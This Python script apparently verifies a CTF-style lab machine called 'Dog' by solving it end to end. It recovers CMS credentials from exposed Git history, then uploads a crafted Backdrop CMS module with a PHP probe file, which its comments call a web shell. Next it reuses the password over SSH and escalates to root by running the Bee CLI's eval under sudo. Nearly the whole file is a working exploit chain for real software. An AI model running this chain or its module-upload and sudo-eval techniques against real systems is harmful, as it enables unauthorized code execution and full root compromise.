#!/usr/bin/env python3
"""Continuous non-root Dog player path: public HTTP -> Web -> SSH User -> sudo Bee Root."""
# Executed before the older segmented acceptance steps on a newly started target.
from __future__ import annotations

import io
import os
import re
import subprocess
import tarfile
from urllib.parse import urljoin

import requests
from bs4 import BeautifulSoup
from recon_stage import inspect as recover_public_git_credentials

BASE = os.environ["DOG_URL"].rstrip("/") + "/"
EXPECTED_WEB = os.environ["DOG_FLAG_WEB"]
EXPECTED_USER = os.environ["DOG_FLAG_USER"]
EXPECTED_ROOT = os.environ["DOG_FLAG_ROOT"]
SSH_PORT = os.environ.get("DOG_SSH_PORT", "12222")
STAGE = os.environ.get("DOG_STAGE", "root").lower()
if STAGE not in {"web", "user", "root"}:
    raise SystemExit("DOG_STAGE must be web, user or root")


def get(session: requests.Session, path: str) -> requests.Response:
    response = session.get(urljoin(BASE, path), timeout=25)
    response.raise_for_status()
    return response


def form_fields(form):
    fields = {}
    for field in form.select("input[name],textarea[name],select[name]"):
        name = field["name"]
        kind = field.get("type", "")
        if kind in ("file", "submit", "button", "image"):
            continue
        if kind in ("checkbox", "radio") and not field.has_attr("checked"):
            continue
        if field.name == "textarea":
            fields[name] = field.get_text()
        else:
            fields[name] = field.get("value", "")
    return fields


def module_archive() -> bytes:
    result = io.BytesIO()
    with tarfile.open(fileobj=result, mode="w:gz") as archive:
        files = {
            "ttpaudit/ttpaudit.info": (
                "name = TTP Audit\n"
                "description = Temporary native CMS module acceptance.\n"
                "package = Other\n"
                "version = 1.x-1.0\n"
                "backdrop = 1.x\n"
                "type = module\n"
            ),
            "ttpaudit/ttpaudit.module": "<?php\n// Minimal ordinary Backdrop module.\n",
            "ttpaudit/probe.php": "<?php echo file_get_contents('/opt/dog/web.txt');\n",
        }
        for name, value in files.items():
            raw = value.encode()
            entry = tarfile.TarInfo(name)
            entry.size = len(raw)
            entry.mode = 0o644
            archive.addfile(entry, io.BytesIO(raw))
    return result.getvalue()


def exploit_backdrop_module_upload(username: str, password: str) -> None:
    session = requests.Session()
    login = get(session, "user/login")
    login_form = BeautifulSoup(login.text, "html.parser").find("form", id="user-login")
    assert login_form is not None, "Native Backdrop login form is missing"
    fields = form_fields(login_form)
    fields.update({"name": username, "pass": password, "op": "Log in"})
    authenticated = session.post(
        urljoin(login.url, login_form.get("action", login.url)),
        data=fields,
        timeout=30,
    )
    authenticated.raise_for_status()
    assert "Dog Blog" in get(session, "admin/content").text, "Recovered CMS credentials did not authenticate"

    probe = None
    for install_attempt in range(3):
        installer = get(session, "admin/installer/manual")
        soup = BeautifulSoup(installer.text, "html.parser")
        form = next(
            (item for item in soup.select("form") if item.select_one('input[type="file"][name]')),
            None,
        )
        assert form is not None, "Native Backdrop manual project installer is unavailable"
        file_input = form.select_one('input[type="file"][name]')
        fields = form_fields(form)
        fields["op"] = "Install"
        upload = session.post(
            urljoin(installer.url, form.get("action", installer.url)),
            data=fields,
            files={file_input["name"]: ("ttpaudit.tar.gz", module_archive(), "application/gzip")},
            timeout=45,
        )
        upload.raise_for_status()
        assert not BeautifulSoup(upload.text, "html.parser").select(".messages.error, .messages--error"), (
            "Native Backdrop installer rejected the uploaded module"
        )

        for _ in range(15):
            candidate = session.get(urljoin(BASE, "modules/ttpaudit/probe.php"), timeout=20)
            if candidate.status_code == 200 and EXPECTED_WEB in candidate.text:
                probe = candidate
                break
            # Follow the actual Backdrop batch/authorization links to complete
            # installation; do not write files into the target container.
            links = [
                item["href"] for item in BeautifulSoup(upload.text, "html.parser").select("a[href]")
                if "batch" in item["href"] or "authorize.php" in item["href"]
            ]
            if links:
                upload = get(session, links[0])
                continue
            if "batch" in upload.url:
                upload = get(session, upload.url)
                continue
            break
        if probe is not None:
            break
        # The original host periodically removes uploaded modules. Reinstall
        # if the cleanup task wins the race before the web shell is invoked.
        print(f"Backdrop module disappeared before execution; reinstall attempt {install_attempt + 2}")
    assert probe is not None, "Uploaded module did not execute through the real Backdrop module path"
    assert probe.text.strip() == EXPECTED_WEB, "Web Flag did not match the immutable release"
    print("PASS: public HTTP Git disclosure -> native Backdrop login -> native module installer -> Web Flag")


def ssh(command: str, password: str, stdin_text=None) -> str:
    env = os.environ.copy()
    env["SSHPASS"] = password
    result = subprocess.run(
        [
            "sshpass", "-e", "ssh",
            "-p", SSH_PORT,
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-o", "ConnectTimeout=10",
            "-o", "LogLevel=ERROR",
            "johncusack@127.0.0.1",
            command,
        ],
        env=env,
        input=stdin_text,
        capture_output=True,
        text=True,
        timeout=35,
    )
    if result.returncode != 0:
        raise AssertionError("SSH player command failed: " + result.stderr[-500:])
    return result.stdout.strip()


def main() -> None:
    if not os.path.exists("/usr/bin/sshpass"):
        raise SystemExit("sshpass is required for the independent player client")

    # Start only from the documented public HTTP endpoint. Reconstruct the
    # leaked Git objects as a remote client; do not read the target image.
    username, password = recover_public_git_credentials(BASE)
    if username != "tiffany" or not password:
        raise AssertionError("Public Git history did not yield the expected CMS identity and credential")
    print("PASS: public Git object reconstruction recovered the CMS identity and credential")

    # Follow the intended Web stage before attempting SSH.
    exploit_backdrop_module_upload(username, password)
    if STAGE == "web":
        print("PASS: Web-only Challenge stopped after the Web Flag; no SSH session was opened")
        return

    # The same recovered credential is reused by the real Linux maintenance
    # account. Retrieve the User Flag over the target's OpenSSH listener.
    user_result = ssh("id -un && cat /home/johncusack/user.txt", password).splitlines()
    if user_result != ["johncusack", EXPECTED_USER]:
        raise AssertionError("SSH foothold did not return the expected johncusack identity and User Flag")
    print("PASS: recovered credential reuse -> SSH johncusack -> User Flag")
    if STAGE == "user":
        ssh("test ! -r /root/root.txt", password)
        print("PASS: User Challenge stopped after the User Flag; Root Flag remains unreadable")
        return

    # Confirm the original password-protected sudo rule, then provide the
    # reused account password to sudo's real stdin prompt.
    sudo_policy = ssh("sudo -S -p '' -l", password, stdin_text=password + "\n")
    if "/usr/local/bin/bee" not in sudo_policy or "NOPASSWD" in sudo_policy:
        raise AssertionError("Bee sudo policy does not match the password-protected original behavior")
    print("PASS: johncusack must authenticate to sudo the upstream Bee CLI")
    # The Root Flag is returned over SSH, not read with docker exec.
    root_result = ssh(
        'cd /var/www/html && sudo -S -p "" /usr/local/bin/bee --root=/var/www/html eval '
        '\'echo file_get_contents("/root/root.txt");\'',
        password,
        stdin_text=password + "\n",
    ).replace("\r", "").strip()
    if root_result != EXPECTED_ROOT:
        raise AssertionError("Real sudo Bee execution did not return the exact Root Flag")
    print("PASS: SSH johncusack -> real sudo Bee CLI -> Root Flag")
    print("DOG_CONTINUOUS_PLAYER_FULL_CHAIN=PASS")


if __name__ == "__main__":
    main()
